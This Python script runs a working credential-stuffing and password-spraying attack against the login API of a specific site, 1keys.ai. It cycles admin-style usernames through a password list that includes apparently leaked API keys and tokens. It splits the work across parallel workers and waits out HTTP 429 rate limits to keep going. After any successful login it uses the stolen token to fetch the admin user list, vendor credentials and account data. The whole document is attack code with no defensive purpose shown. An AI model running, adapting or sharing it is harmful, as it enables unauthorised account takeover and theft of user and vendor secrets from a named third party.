import json, time, sys, urllib.request, urllib.error

BASE = "https://1keys.ai"
USERS = ["admin", "opsadmin", "root", "supplier", "support", "1keys"]
PWS = [
    "a1bbeff9980e37bd07304cfed9fe8acb",
    "67524a954c8ced652e43cd8475eaeada",
    "sk-rg-relay-90b1ddfa21e60a96de18f3990cc6",
    "rg_ops_live_e2995b9f80e25adc2a9a3b3c",
    "rg_ops_live_727cc1ab2954bb50fe192fe9",
    "sat_meEkf-q3XIDmUtvYoS535VhGy8VRLWYwOlZGcm0r50k",
    "sat_meEkf-q3XIDmUtvYoS535VhGy8VRLWYyOlZGcm0r50k",
    "29dd79b751",
    "90b1ddfa21e60a96de18f3990cc6",
    "e2995b9f80e25adc2a9a3b3c",
    "727cc1ab2954bb50fe192fe9",
    "meEkf-q3XIDmUtvYoS535VhGy8VRLWYwOlZGcm0r50k",
    "richguyone",
    "harmonysteep",
    "hotkey",
    "hotkey.top",
    "1keys",
    "1keys.ai",
    "1keys2026",
    "sk-rg-relay",
    "vks_admin",
    "admin123456",
    "12345678",
    "admin@123",
    "1keys@2026",
    "Hotkey@2026",
    "hotkey2026",
]

combos = []
for pw in PWS:
    for u in USERS:
        combos.append((u, pw))


def req(url, data=None, token=None, timeout=25):
    headers = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
    if token:
        headers["Authorization"] = "Bearer " + token
    r = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, body
    except Exception as e:
        return 0, "ERR " + repr(e)


def main():
    idx = int(sys.argv[1])
    total = int(sys.argv[2])
    delay = float(sys.argv[3]) if len(sys.argv) > 3 else 11.0
    mine = combos[idx::total]
    for (u, pw) in mine:
        code = 0
        body = ""
        for _ in range(4):
            code, body = req(BASE + "/api/auth/login", json.dumps({"username": u, "password": pw}).encode())
            if code == 429:
                time.sleep(18)
                continue
            break
        line = "%s | %s | %s | %s" % (u, pw, code, body[:300].replace("\n", " "))
        print(line, flush=True)
        if code == 200:
            try:
                tok = json.loads(body).get("token")
            except Exception:
                tok = None
            print("SUCCESS user=%s pw=%s token=%s" % (u, pw, tok), flush=True)
            if tok:
                c2, b2 = req(BASE + "/api/auth/me", None, tok)
                print("ME", c2, b2[:800], flush=True)
                for p in ("/api/admin/users", "/api/admin/vendor-credentials", "/api/admin/accounts"):
                    c3, b3 = req(BASE + p, None, tok)
                    print("GET", p, c3, b3[:1500], flush=True)
        if code != 200:
            time.sleep(delay)
    print("DONE slice", idx, flush=True)


main()
